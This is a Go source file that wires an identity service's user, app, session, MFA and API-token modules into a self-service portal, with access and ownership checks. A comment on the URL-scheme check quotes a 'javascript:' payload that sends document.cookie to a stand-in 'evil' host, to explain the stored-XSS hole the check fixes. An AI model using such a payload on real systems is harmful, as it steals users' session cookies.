package app

// portal.* querier adapters wiring user / app / session / mfa / identity
// domain modules into the portal gateway's interfaces.

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/url"
	"strconv"
	"strings"
	"time"

	"github.com/imkerbos/mxid/internal/bootstrap"
	"github.com/imkerbos/mxid/internal/domain/apitoken"
	"github.com/imkerbos/mxid/internal/domain/app"
	"github.com/imkerbos/mxid/internal/domain/appaccess"
	"github.com/imkerbos/mxid/internal/domain/audit"
	"github.com/imkerbos/mxid/internal/domain/user"
	"github.com/imkerbos/mxid/internal/gateway/portal"
	"github.com/imkerbos/mxid/pkg/crypto"
	"github.com/imkerbos/mxid/pkg/event"
	"github.com/imkerbos/mxid/pkg/session"
	"github.com/imkerbos/mxid/pkg/snowflake"
	"go.uber.org/zap"
	"gorm.io/gorm"
)

/* ─────────── User ─────────── */

type portalUserQuerierAdapter struct {
	userModule *user.Module
	logger     *zap.Logger
}

func buildPortalUserQuerier(m *user.Module, logger *zap.Logger) portal.UserQuerier {
	return &portalUserQuerierAdapter{userModule: m, logger: logger}
}

// accountByEmail finds the account an address signs in to or receives a
// credential for. An address several accounts hold identifies none of them: the
// caller sees "no such account" and the log names the accounts, by id only.
func accountByEmail(ctx context.Context, repo user.Repository, logger *zap.Logger, tenantID int64, email string) (*user.User, error) {
	u, err := repo.GetByEmail(ctx, tenantID, email)
	var ambiguous *user.AmbiguousEmailError
	if errors.As(err, &ambiguous) {
		logger.Warn("email lookup refused: several accounts hold the address",
			zap.Int64s("user_ids", ambiguous.UserIDs))
		return nil, gorm.ErrRecordNotFound
	}
	return u, err
}

func (a *portalUserQuerierAdapter) GetByID(ctx context.Context, userID int64) (*portal.UserInfo, error) {
	u, err := a.userModule.Repo.GetByID(ctx, userID)
	if err != nil {
		return nil, err
	}
	info := &portal.UserInfo{
		ID: u.ID, Username: u.Username, Status: u.Status,
		LastLoginAt: u.LastLoginAt, EmailVerified: u.EmailVerified,
	}
	if u.DisplayName != nil {
		info.DisplayName = *u.DisplayName
	}
	if u.Email != nil {
		info.Email = *u.Email
	}
	if u.Phone != nil {
		info.Phone = *u.Phone
	}
	if u.Avatar != nil {
		info.Avatar = *u.Avatar
	}
	info.HasPassword = crypto.HasUsablePassword(u.PasswordHash)
	return info, nil
}

func (a *portalUserQuerierAdapter) GetDetail(ctx context.Context, userID int64) (*portal.UserDetail, error) {
	d, err := a.userModule.Service.GetDetail(ctx, userID)
	if err != nil {
		return nil, err
	}
	return &portal.UserDetail{
		Gender: d.Gender, Birthday: d.Birthday, Address: d.Address,
		EmployeeNo: d.EmployeeNo, JobTitle: d.JobTitle, Department: d.Department,
	}, nil
}

// UpdateProfile writes the mutable self-service profile fields directly via
// the repo (bypassing user.Service.Update, which also handles admin-only
// fields like status). It still has to replicate Update's email/phone
// uniqueness checks below — otherwise a duplicate would hit the DB's unique
// constraint and surface as a raw, undiscriminated error (500) instead of
// the same ErrEmailExists/ErrPhoneExists 409 the console admin-edit path
// reports.
func (a *portalUserQuerierAdapter) UpdateProfile(ctx context.Context, userID int64, displayName, phone, email string) error {
	u, err := a.userModule.Repo.GetByID(ctx, userID)
	if err != nil {
		return err
	}
	// Only what changed is written, as in user.Service.Update.
	columns := map[string]any{}
	if displayName != "" && !equalStringPtr(u.DisplayName, &displayName) {
		columns["display_name"] = displayName
	}
	pCopy := phone
	newPhone := &pCopy
	if phone == "" {
		newPhone = nil
	}
	phoneChanged := !equalStringPtr(u.Phone, newPhone)
	if phoneChanged && newPhone != nil {
		if _, err := a.userModule.Repo.GetByPhone(ctx, u.TenantID, *newPhone); err == nil {
			return user.ErrPhoneExists
		} else if !errors.Is(err, gorm.ErrRecordNotFound) {
			return fmt.Errorf("check phone: %w", err)
		}
	}
	if phoneChanged {
		columns["phone"] = newPhone
	}

	eCopy := email
	newEmail := &eCopy
	if email == "" {
		newEmail = nil
	}
	emailChanged := !equalStringPtr(u.Email, newEmail)
	if emailChanged && newEmail != nil {
		if taken, err := user.EmailTaken(ctx, a.userModule.Repo, u.TenantID, *newEmail, userID); err != nil {
			return err
		} else if taken {
			return user.ErrEmailExists
		}
	}
	if emailChanged {
		columns["email"] = newEmail
		columns["email_verified"] = false
		columns["email_verified_at"] = nil
	}
	return a.userModule.Repo.UpdateFields(ctx, userID, columns)
}

func equalStringPtr(a, b *string) bool {
	switch {
	case a == nil && b == nil:
		return true
	case a == nil || b == nil:
		return false
	}
	return *a == *b
}

func (a *portalUserQuerierAdapter) MarkEmailVerified(ctx context.Context, userID int64) error {
	u, err := a.userModule.Repo.GetByID(ctx, userID)
	if err != nil {
		return err
	}
	if u.EmailVerified {
		return nil
	}
	if u.Email == nil {
		return errors.New("mark email verified: user has no email")
	}
	return a.userModule.Repo.MarkEmailVerified(ctx, userID, *u.Email)
}

func (a *portalUserQuerierAdapter) GetEmail(ctx context.Context, userID int64) (string, error) {
	u, err := a.userModule.Repo.GetByID(ctx, userID)
	if err != nil {
		return "", err
	}
	if u.Email == nil {
		return "", nil
	}
	return *u.Email, nil
}

func (a *portalUserQuerierAdapter) UpdateAvatar(ctx context.Context, userID int64, avatar string) error {
	return a.userModule.Repo.UpdateAvatar(ctx, userID, avatar)
}

func (a *portalUserQuerierAdapter) ChangePassword(ctx context.Context, userID int64, oldPassword, newPassword string) error {
	return a.userModule.Service.ChangePassword(ctx, userID, &user.ChangePasswordRequest{
		OldPassword: oldPassword, NewPassword: newPassword,
	})
}

// SetInitialPassword sets a first-time password for an external-IdP account
// with no local password. The domain service refuses if a usable password
// already exists, so this can't bypass the old-password check.
func (a *portalUserQuerierAdapter) SetInitialPassword(ctx context.Context, userID int64, newPassword string) error {
	return a.userModule.Service.SetInitialPassword(ctx, userID, newPassword)
}

// LookupByEmail returns the matching user_id or 0 if no row exists. Errors
// other than not-found bubble up; not-found returns (0, nil) so the handler
// can keep the response timing identical between hit and miss.
func (a *portalUserQuerierAdapter) LookupByEmail(ctx context.Context, tenantID int64, email string) (int64, error) {
	u, err := accountByEmail(ctx, a.userModule.Repo, a.logger, tenantID, email)
	if err != nil {
		if errors.Is(err, gorm.ErrRecordNotFound) {
			return 0, nil
		}
		return 0, err
	}
	return u.ID, nil
}

// ResetPassword sets a new password without an old-password check. Used by
// the portal password-reset handler after the recovery token is consumed.
// MustChange=false so the user lands on their dashboard directly — they
// just proved possession of the email.
func (a *portalUserQuerierAdapter) ResetPassword(ctx context.Context, userID int64, newPassword string) error {
	mustChange := false
	return a.userModule.Service.ResetPassword(ctx, userID, &user.ResetPasswordRequest{
		NewPassword: newPassword,
		MustChange:  &mustChange,
	})
}

// LookupByPhone returns the matching user_id or 0 on miss. Phone strings
// pass through unchanged (caller normalises if needed).
func (a *portalUserQuerierAdapter) LookupByPhone(ctx context.Context, tenantID int64, phone string) (int64, error) {
	u, err := a.userModule.Repo.GetByPhone(ctx, tenantID, phone)
	if err != nil {
		if errors.Is(err, gorm.ErrRecordNotFound) {
			return 0, nil
		}
		return 0, err
	}
	return u.ID, nil
}

// UpdateLastLogin stamps last_login_at / last_login_ip. Delegates to the same
// repo method the password engine uses, so passwordless portal logins (SMS
// OTP, magic link) record last-login consistently.
func (a *portalUserQuerierAdapter) UpdateLastLogin(ctx context.Context, userID int64, ip string) error {
	return a.userModule.Repo.UpdateLastLogin(ctx, userID, ip)
}

/* ─────────── App ─────────── */

// errNoAppAccessService is the portal app adapters' fail-closed answer when no
// access-policy service is wired. Production always wires one, so this is a
// defence, not a reachable state — and it is an error rather than an empty
// list so the misconfiguration surfaces in the log instead of looking like a
// user with no apps. Mirrors GetAppLaunchURL, which denies for the same reason.
var errNoAppAccessService = errors.New("portal app access policy service not wired")

type portalAppQuerierAdapter struct {
	app       *bootstrap.App
	idGen     *snowflake.Generator
	appModule *app.Module
	issuer    string
	accessSvc *appaccess.Service
}

func buildPortalAppQuerier(a *bootstrap.App, m *app.Module, issuer string, accessSvc *appaccess.Service) portal.AppQuerier {
	return &portalAppQuerierAdapter{app: a, idGen: a.IDGen, appModule: m, issuer: issuer, accessSvc: accessSvc}
}

// maxPortalApps bounds the apps one portal request loads: twice what the sidebar
// counts used to load, well above what a person can browse as cards. Past it the
// newest maxPortalApps are both listed and counted, and the cut is logged. The
// API's q filters before the bound, so it still reaches the rest; the portal
// page searches only what it was sent.
const maxPortalApps = 1000

// authorizedApps is the one set the card list and the sidebar counts are both
// built from: apps the access policy allows the user, enabled, visible to the
// tenant, matching q, newest first, at most maxPortalApps. Authorisation is
// applied before the bound, so apps the user cannot open never use it up.
func (a *portalAppQuerierAdapter) authorizedApps(ctx context.Context, userID, tenantID int64, q string) ([]*app.App, error) {
	if a.accessSvc == nil {
		return nil, errNoAppAccessService
	}
	ids, err := a.accessSvc.AppsForUser(ctx, userID, tenantID)
	if err != nil {
		return nil, fmt.Errorf("apps for user: %w", err)
	}
	// One row past the bound tells "exactly full" from "cut".
	apps, err := a.appModule.Repo.ListEnabledByIDs(ctx, tenantID, ids, strings.TrimSpace(q), maxPortalApps+1)
	if err != nil {
		return nil, err
	}
	if len(apps) > maxPortalApps {
		apps = apps[:maxPortalApps]
		if a.app.Logger != nil {
			a.app.Logger.Warn("portal app list truncated",
				zap.Int64("user_id", userID), zap.Int64("tenant_id", tenantID), zap.Int("limit", maxPortalApps))
		}
	}
	return apps, nil
}

func (a *portalAppQuerierAdapter) ListAuthorizedApps(ctx context.Context, userID, tenantID int64, q string) ([]*portal.AppInfo, error) {
	apps, err := a.authorizedApps(ctx, userID, tenantID, q)
	if err != nil {
		return nil, err
	}
	// Pre-fetch group memberships for the candidate app set so we set
	// AppInfo.GroupIDs in O(N) without N round-trips.
	candidateIDs := make([]int64, 0, len(apps))
	for _, ap := range apps {
		candidateIDs = append(candidateIDs, ap.ID)
	}
	groupsByApp := map[int64][]int64{}
	if len(candidateIDs) > 0 {
		type rel struct {
			AppID   int64 `gorm:"column:app_id"`
			GroupID int64 `gorm:"column:group_id"`
		}
		var rels []rel
		if err := a.app.DB.WithContext(ctx).
			Table("mxid_app_group_rel").
			Select("app_id, group_id").
			Where("app_id IN ?", candidateIDs).
			Scan(&rels).Error; err != nil {
			return nil, fmt.Errorf("load app group rels: %w", err)
		}
		for _, r := range rels {
			groupsByApp[r.AppID] = append(groupsByApp[r.AppID], r.GroupID)
		}
	}
	result := make([]*portal.AppInfo, 0, len(apps))
	for _, ap := range apps {
		gids := groupsByApp[ap.ID]
		gidStrs := make([]string, len(gids))
		for i, gid := range gids {
			gidStrs[i] = strconv.FormatInt(gid, 10)
		}
		info := &portal.AppInfo{
			ID: ap.ID, Name: ap.Name, Code: ap.Code,
			Protocol: ap.Protocol, ClientType: ap.ClientType,
			GroupIDs: gidStrs,
		}
		if ap.Icon != nil {
			info.Icon = *ap.Icon
			info.LogoURL = *ap.Icon
		}
		if ap.Env != nil {
			info.Env = *ap.Env
		}
		if ap.Description != nil {
			info.Description = *ap.Description
		}
		if ap.HomeURL != nil {
			info.HomeURL = *ap.HomeURL
		}
		if ap.LoginURL != nil {
			info.LoginURL = *ap.LoginURL
		}
		result = append(result, info)
	}
	return result, nil
}

// ListAuthorizedAppGroups returns each group with the count of apps the
// requesting user can access. Groups with zero accessible apps are still
// returned so the sidebar shape stays stable (frontend hides empty ones
// if it wants — server stays declarative).
func (a *portalAppQuerierAdapter) ListAuthorizedAppGroups(ctx context.Context, userID, tenantID int64) ([]*portal.AppGroupInfo, error) {
	// Count exactly the apps the card list renders. A rel row may point at a
	// hard-deleted app (orphan rel whose FK cascade never fired), a disabled one
	// or one the user cannot open; none of those may inflate the sidebar number.
	apps, err := a.authorizedApps(ctx, userID, tenantID, "")
	if err != nil {
		return nil, err
	}
	listed := make(map[int64]struct{}, len(apps))
	for _, ap := range apps {
		listed[ap.ID] = struct{}{}
	}
	groups, err := a.appModule.Repo.ListGroups(ctx, tenantID)
	if err != nil {
		return nil, fmt.Errorf("list groups: %w", err)
	}
	// Pull group → app_ids in one shot.
	type rel struct {
		GroupID int64 `gorm:"column:group_id"`
		AppID   int64 `gorm:"column:app_id"`
	}
	var rels []rel
	if len(groups) > 0 {
		groupIDs := make([]int64, len(groups))
		for i, g := range groups {
			groupIDs[i] = g.ID
		}
		if err := a.app.DB.WithContext(ctx).
			Table("mxid_app_group_rel").
			Select("group_id, app_id").
			Where("group_id IN ?", groupIDs).
			Scan(&rels).Error; err != nil {
			return nil, fmt.Errorf("load group rels: %w", err)
		}
	}
	countByGroup := map[int64]int{}
	for _, r := range rels {
		if _, ok := listed[r.AppID]; !ok {
			continue
		}
		countByGroup[r.GroupID]++
	}
	out := make([]*portal.AppGroupInfo, 0, len(groups))
	for _, g := range groups {
		var parentIDStr *string
		if g.ParentID != nil {
			s := strconv.FormatInt(*g.ParentID, 10)
			parentIDStr = &s
		}
		out = append(out, &portal.AppGroupInfo{
			ID: g.ID, Name: g.Name, Code: g.Code,
			ParentID:  parentIDStr,
			SortOrder: g.SortOrder, AppCount: countByGroup[g.ID],
		})
	}
	return out, nil
}

// ListFavoriteAppIDs returns favorited app IDs in display order. We do NOT
// filter by current access policy here — if the user pinned an app and
// later lost access, the frontend simply omits it because the corresponding
// AppInfo will be absent from /apps. Keeps favorite reads cheap.
func (a *portalAppQuerierAdapter) ListFavoriteAppIDs(ctx context.Context, userID int64) ([]int64, error) {
	if a.appModule.FavRepo == nil {
		return nil, nil
	}
	return a.appModule.FavRepo.ListAppIDs(ctx, userID)
}

// AddFavorite pins an app for the user. Idempotent via repo OnConflict.
func (a *portalAppQuerierAdapter) AddFavorite(ctx context.Context, userID, tenantID, appID int64) error {
	if a.appModule.FavRepo == nil {
		return fmt.Errorf("favorites repository not wired")
	}
	return a.appModule.FavRepo.Add(ctx, &app.UserAppFavorite{
		ID: a.idGen.Generate(), TenantID: tenantID, UserID: userID, AppID: appID,
		CreatedAt: time.Now(),
	})
}

// RemoveFavorite unpins. Idempotent (no error on absent row).
func (a *portalAppQuerierAdapter) RemoveFavorite(ctx context.Context, userID, appID int64) error {
	if a.appModule.FavRepo == nil {
		return nil
	}
	return a.appModule.FavRepo.Remove(ctx, userID, appID)
}

// ReorderFavorites delegates to the repo. The repo silently skips unknown
// app_ids so racing add/remove with reorder doesn't 500.
func (a *portalAppQuerierAdapter) ReorderFavorites(ctx context.Context, userID int64, orderedAppIDs []int64) error {
	if a.appModule.FavRepo == nil {
		return fmt.Errorf("favorites repository not wired")
	}
	_, err := a.appModule.FavRepo.Reorder(ctx, userID, orderedAppIDs)
	return err
}

// ListRecentAppIDs derives recency from the audit log so we never had to
// add a dedicated launch-history table. The (actor_id, event_type,
// created_at DESC) index keeps this fast even at 10M+ audit rows.
// Returns unique app IDs in most-recent-first order, capped at `limit`.
func (a *portalAppQuerierAdapter) ListRecentAppIDs(ctx context.Context, userID, tenantID int64, limit int) ([]int64, error) {
	if limit <= 0 {
		limit = 4
	}
	if limit > 20 {
		limit = 20
	}
	// SELECT DISTINCT ON (resource_id) — Postgres keeps the first row per
	// resource_id matched in the ORDER BY, so we collapse repeat launches
	// to "last launched per app" in one pass without a window function.
	type row struct {
		AppID int64 `gorm:"column:app_id"`
	}
	var rows []row
	q := a.app.DB.WithContext(ctx).
		Raw(`
SELECT app_id FROM (
    SELECT DISTINCT ON (resource_id) resource_id AS app_id, created_at
    FROM mxid_audit_log
    WHERE tenant_id = ? AND actor_id = ? AND event_type = ?
      AND resource_type = 'app' AND resource_id IS NOT NULL
    ORDER BY resource_id, created_at DESC
) latest
ORDER BY latest.created_at DESC
LIMIT ?`, tenantID, userID, event.AppLaunched, limit)
	if err := q.Scan(&rows).Error; err != nil {
		return nil, fmt.Errorf("recent apps: %w", err)
	}
	ids := make([]int64, len(rows))
	for i, r := range rows {
		ids[i] = r.AppID
	}
	return ids, nil
}

// formLoginURL pulls login_url out of a form app's protocol_config blob. The
// console form-config writes the URL there (not the mxid_app.login_url column),
// so launch must read it from the same place. Returns "" when absent/malformed.
func formLoginURL(raw json.RawMessage) string {
	if len(raw) == 0 {
		return ""
	}
	var pc struct {
		LoginURL string `json:"login_url"`
	}
	_ = json.Unmarshal(raw, &pc)
	return pc.LoginURL
}

// launchableURL returns u when it is a target a browser may safely be sent to,
// and "" otherwise.
//
// The portal navigates to whatever this adapter returns —
// win.location.replace(launch_url) — and several branches return a URL an
// administrator typed into the console (home_url, a form app's login_url).
// Those fields are only length-checked, so "javascript:fetch('https://evil/'+
// document.cookie)" is storable and was returned verbatim: an operator holding
// app.update could run script in every portal user's browser, on the portal's
// own origin. Confirmed against a live instance before this check existed.
//
// Only absolute http(s) URLs with a host qualify. A relative path would be a
// navigation inside the portal rather than a launch, and a scheme-less value
// cannot be a real application.
func launchableURL(u string) string {
	parsed, err := url.Parse(strings.TrimSpace(u))
	if err != nil {
		return ""
	}
	switch strings.ToLower(parsed.Scheme) {
	case "http", "https":
	default:
		return ""
	}
	if parsed.Host == "" {
		return ""
	}
	return u
}

func (a *portalAppQuerierAdapter) GetAppLaunchURL(ctx context.Context, appID, userID int64, tenantID int64) (string, error) {
	// Re-decide access here. appID comes from the URL, so without this any
	// signed-in portal user could enumerate ids and read an unauthorized app's
	// launch target (OIDC client_id, CAS service URL, a form app's third-party
	// login page) — and stamp an app.launched audit row under their own name.
	// Same authority the app list filters cards with, and the same one the EE
	// form-fill reveal gates on. Fail closed when it is absent.
	if a.accessSvc == nil {
		return "", portal.ErrAppAccessDenied
	}
	dec, err := a.accessSvc.CanAccess(ctx, userID, appID, tenantID)
	if err != nil {
		return "", fmt.Errorf("app access check: %w", err)
	}
	if dec == nil || !dec.Allowed {
		return "", portal.ErrAppAccessDenied
	}
	ap, err := a.appModule.Repo.GetByID(ctx, appID)
	if err != nil {
		return "", err
	}
	switch ap.Protocol {
	case app.ProtocolOIDC:
		if u := launchableURL(deref(ap.HomeURL)); u != "" {
			return u, nil
		}
		if ap.ClientID != nil {
			// idp_initiated=1 marks this as a portal app-list launch so /authorize
			// skips the SSO login-confirmation screen (seamless). SP-initiated
			// logins (the app sends the user to /authorize) omit it and confirm.
			return fmt.Sprintf("%s/protocol/oidc/authorize?client_id=%s&response_type=code&scope=openid+profile+email&idp_initiated=1", a.issuer, *ap.ClientID), nil
		}
	case app.ProtocolSAML:
		return fmt.Sprintf("%s/protocol/saml/%s/sso", a.issuer, ap.Code), nil
	case app.ProtocolCAS:
		if ap.LoginURL != nil {
			// idp_initiated=1 → portal launch skips the SSO confirmation (seamless).
			return fmt.Sprintf("%s/protocol/cas/%s/login?service=%s&idp_initiated=1", a.issuer, ap.Code, *ap.LoginURL), nil
		}
	case app.ProtocolForm:
		// Form-fill app: open the target login page; the browser extension
		// detects the origin and auto-submits the stored credential. The login URL
		// lives in protocol_config (that's where the console form config writes
		// it) — NOT the mxid_app.login_url column, which stays empty for form
		// apps. Reading only the column made a configured form app fail with "no
		// login URL". Fall through to the column/home fallbacks if absent.
		if u := launchableURL(formLoginURL(ap.ProtocolConfig)); u != "" {
			return u, nil
		}
	}
	if u := launchableURL(deref(ap.HomeURL)); u != "" {
		return u, nil
	}
	if u := launchableURL(deref(ap.LoginURL)); u != "" {
		return u, nil
	}
	// No resolvable target — for a form-fill app this just means it isn't
	// configured yet. Sentinel so the handler answers 4xx, not 500.
	return "", portal.ErrNoLaunchURL
}

func (a *portalAppQuerierAdapter) AppName(ctx context.Context, appID int64) (string, error) {
	ap, err := a.appModule.Repo.GetByID(ctx, appID)
	if err != nil {
		return "", err
	}
	return ap.Name, nil
}

/* ─────────── Session ─────────── */

type portalSessionQuerierAdapter struct {
	sessionMgr *session.Manager
	logger     *zap.Logger
}

func buildPortalSessionQuerier(mgr *session.Manager, logger *zap.Logger) portal.SessionQuerier {
	return &portalSessionQuerierAdapter{sessionMgr: mgr, logger: logger}
}

func (a *portalSessionQuerierAdapter) ListSessions(ctx context.Context, namespace string, userID int64) ([]*portal.SessionInfo, error) {
	sessions, err := a.sessionMgr.ListByUser(ctx, namespace, userID)
	if err != nil {
		return nil, err
	}
	result := make([]*portal.SessionInfo, len(sessions))
	for i, s := range sessions {
		result[i] = &portal.SessionInfo{
			ID: s.ID, IP: s.IP, UserAgent: s.UserAgent, AuthType: s.AuthType,
			CreatedAt: s.CreatedAt, LastActiveAt: s.LastActiveAt,
		}
	}
	return result, nil
}

func (a *portalSessionQuerierAdapter) DeleteSession(ctx context.Context, namespace, sessionID string, userID int64) error {
	// Ownership guard: only delete the session if it belongs to the caller.
	// The id is opaque, so without this a portal user could revoke another
	// user's session by id. Not-found / not-owned is a secure no-op (no delete,
	// no info leak about whether the id exists).
	sess, err := a.sessionMgr.Get(ctx, namespace, sessionID)
	if err != nil || sess == nil || sess.UserID != userID {
		return nil
	}
	return a.sessionMgr.Delete(ctx, namespace, sessionID)
}

func (a *portalSessionQuerierAdapter) DeleteAllByUserExcept(ctx context.Context, namespace string, userID int64, exceptSID string) error {
	sessions, err := a.sessionMgr.ListByUser(ctx, namespace, userID)
	if err != nil {
		return err
	}
	for _, s := range sessions {
		if s.ID == exceptSID {
			continue
		}
		_ = a.sessionMgr.Delete(ctx, namespace, s.ID)
	}
	return nil
}

func (a *portalSessionQuerierAdapter) MarkStepUpFresh(ctx context.Context, namespace, sessionID string) error {
	return a.sessionMgr.MarkMFAVerified(ctx, namespace, sessionID)
}

func (a *portalSessionQuerierAdapter) ClearStepUpOfOthers(ctx context.Context, userID int64, keepSessionID string) {
	if err := a.sessionMgr.ClearStepUpOfOthers(ctx, userID, keepSessionID); err != nil {
		a.logger.Warn("clear step-up of other sessions failed", zap.Int64("user_id", userID), zap.Error(err))
	}
}

func (a *portalSessionQuerierAdapter) StepUpFreshWithin(ctx context.Context, namespace, sessionID string, window time.Duration, hasFactor bool) bool {
	if sessionID == "" {
		return false
	}
	sess, err := a.sessionMgr.Get(ctx, namespace, sessionID)
	if err != nil || sess == nil {
		return false
	}
	return sess.StepUpFresh(time.Now(), window, hasFactor)
}

func (a *portalSessionQuerierAdapter) LoginProofFreshWithin(ctx context.Context, namespace, sessionID string, window time.Duration) bool {
	if sessionID == "" {
		return false
	}
	sess, err := a.sessionMgr.Get(ctx, namespace, sessionID)
	return err == nil && sess != nil && sess.LoginProofFresh(time.Now(), window)
}

func (a *portalSessionQuerierAdapter) AnyLoginProofFreshWithin(ctx context.Context, namespace, sessionID string, window time.Duration) bool {
	if sessionID == "" {
		return false
	}
	sess, err := a.sessionMgr.Get(ctx, namespace, sessionID)
	return err == nil && sess != nil && sess.AnyLoginProofFresh(time.Now(), window)
}

/* ─────────── MFA ─────────── */

type portalMFAQuerierAdapter struct{ userModule *user.Module }

func buildPortalMFAQuerier(m *user.Module) portal.MFAQuerier {
	return &portalMFAQuerierAdapter{userModule: m}
}

func (a *portalMFAQuerierAdapter) ListMFA(ctx context.Context, userID int64) ([]*portal.MFAInfo, error) {
	mfas, err := a.userModule.Service.ListMFA(ctx, userID)
	if err != nil {
		return nil, err
	}
	result := make([]*portal.MFAInfo, len(mfas))
	for i, m := range mfas {
		result[i] = &portal.MFAInfo{Type: m.Type, IsDefault: m.IsDefault, Verified: m.Verified}
	}
	return result, nil
}

func (a *portalMFAQuerierAdapter) SetupTOTP(ctx context.Context, userID int64, sessionID string) (string, string, error) {
	return a.userModule.Service.SetupTOTP(ctx, userID, sessionID)
}

func (a *portalMFAQuerierAdapter) ActivateTOTP(ctx context.Context, userID int64, sessionID, code string) error {
	return a.userModule.Service.ActivateTOTP(ctx, userID, sessionID, code)
}

func (a *portalMFAQuerierAdapter) VerifyTOTP(ctx context.Context, userID int64, code string) error {
	return a.userModule.Service.VerifyTOTP(ctx, userID, code)
}

func (a *portalMFAQuerierAdapter) DeleteTOTP(ctx context.Context, userID int64) error {
	// Use service path so backup codes are wiped along with the factor.
	return a.userModule.Service.DeleteMFA(ctx, userID, "totp")
}

func (a *portalMFAQuerierAdapter) GenerateBackupCodes(ctx context.Context, userID int64) ([]string, error) {
	return a.userModule.Service.GenerateBackupCodes(ctx, userID)
}

func (a *portalMFAQuerierAdapter) CountBackupCodes(ctx context.Context, userID int64) (int, error) {
	return a.userModule.Service.CountBackupCodes(ctx, userID)
}

/* ─────────── Identity ─────────── */

type portalIdentityQuerierAdapter struct{ userModule *user.Module }

func buildPortalIdentityQuerier(m *user.Module) portal.IdentityQuerier {
	return &portalIdentityQuerierAdapter{userModule: m}
}

func (a *portalIdentityQuerierAdapter) ListIdentities(ctx context.Context, userID int64) ([]*portal.IdentityInfo, error) {
	ids, err := a.userModule.Service.ListIdentities(ctx, userID)
	if err != nil {
		return nil, err
	}
	result := make([]*portal.IdentityInfo, len(ids))
	for i, id := range ids {
		result[i] = &portal.IdentityInfo{ProviderType: id.ProviderType, ProviderID: id.ProviderID}
		if id.ExternalName != nil {
			result[i].ExternalName = *id.ExternalName
		}
	}
	return result, nil
}

/* ─────────── API tokens ─────────── */

type portalAPITokenAdapter struct{ svc *apitoken.Service }

func buildPortalAPITokenQuerier(svc *apitoken.Service) portal.APITokenQuerier {
	return &portalAPITokenAdapter{svc: svc}
}

func (a *portalAPITokenAdapter) List(ctx context.Context, userID int64) ([]*portal.APITokenInfo, error) {
	rows, err := a.svc.ListByUser(ctx, userID)
	if err != nil {
		return nil, err
	}
	out := make([]*portal.APITokenInfo, 0, len(rows))
	for _, t := range rows {
		out = append(out, toTokenInfo(t, ""))
	}
	return out, nil
}

func (a *portalAPITokenAdapter) Create(ctx context.Context, userID, tenantID int64, name string, scopes []string, expiresInDays int) (*portal.APITokenInfo, error) {
	expires := time.Duration(0)
	if expiresInDays > 0 {
		expires = time.Duration(expiresInDays) * 24 * time.Hour
	}
	res, err := a.svc.Create(ctx, apitoken.CreateInput{
		UserID: userID, TenantID: tenantID, Name: name, Scopes: scopes, ExpiresIn: expires,
	})
	if err != nil {
		return nil, err
	}
	return toTokenInfo(res.Token, res.Plaintext), nil
}

func (a *portalAPITokenAdapter) Revoke(ctx context.Context, userID, tokenID int64) error {
	return a.svc.Revoke(ctx, userID, tokenID)
}

func toTokenInfo(t *apitoken.Token, plaintext string) *portal.APITokenInfo {
	return &portal.APITokenInfo{
		ID:         t.ID,
		Name:       t.Name,
		Prefix:     t.Prefix,
		Scopes:     apitoken.ScopesOf(t),
		ExpiresAt:  t.ExpiresAt,
		LastUsedAt: t.LastUsedAt,
		RevokedAt:  t.RevokedAt,
		CreatedAt:  t.CreatedAt,
		Plaintext:  plaintext,
	}
}

/* ─────────── Login history ─────────── */

type portalLoginHistoryAdapter struct{ auditModule *audit.Module }

func buildPortalLoginHistoryQuerier(m *audit.Module) portal.LoginHistoryQuerier {
	return &portalLoginHistoryAdapter{auditModule: m}
}

// ListLoginHistory queries the audit log for the user's own login-related
// events (success/fail/logout). The audit log already retains everything
// needed; no separate table.
func (a *portalLoginHistoryAdapter) ListLoginHistory(ctx context.Context, tenantID, userID int64, limit int) ([]*portal.LoginEvent, error) {
	if a.auditModule == nil || a.auditModule.Service == nil {
		return nil, nil
	}
	uid := userID
	rows, _, err := a.auditModule.Service.List(ctx, audit.ListParams{
		TenantID: tenantID,
		Page:     1,
		PageSize: limit,
		ActorID:  &uid,
		EventTypes: []string{
			event.LoginSuccess, event.LoginFailed, event.Logout,
		},
	})
	if err != nil {
		return nil, err
	}
	out := make([]*portal.LoginEvent, 0, len(rows))
	for _, r := range rows {
		ev := &portal.LoginEvent{
			EventType: r.EventType,
			Success:   r.EventType == event.LoginSuccess || r.EventType == event.Logout,
			CreatedAt: r.CreatedAt,
		}
		if r.IP != nil {
			ev.IP = *r.IP
		}
		if r.UserAgent != nil {
			ev.UserAgent = *r.UserAgent
		}
		// Detail JSON carries the reason for failed attempts.
		if reason := extractReason(r.Detail); reason != "" {
			ev.Reason = reason
		}
		out = append(out, ev)
	}
	return out, nil
}

// extractReason pulls "reason" out of the audit detail JSONB blob without
// pulling in a full json decoder dance — best-effort, since the field is
// purely informational.
func extractReason(detail []byte) string {
	if len(detail) == 0 {
		return ""
	}
	// Cheap textual scan; the JSON is always well-formed because we
	// serialize it ourselves.
	const key = `"reason":"`
	idx := strings.Index(string(detail), key)
	if idx < 0 {
		return ""
	}
	start := idx + len(key)
	end := strings.IndexByte(string(detail)[start:], '"')
	if end < 0 {
		return ""
	}
	return string(detail)[start : start+end]
}
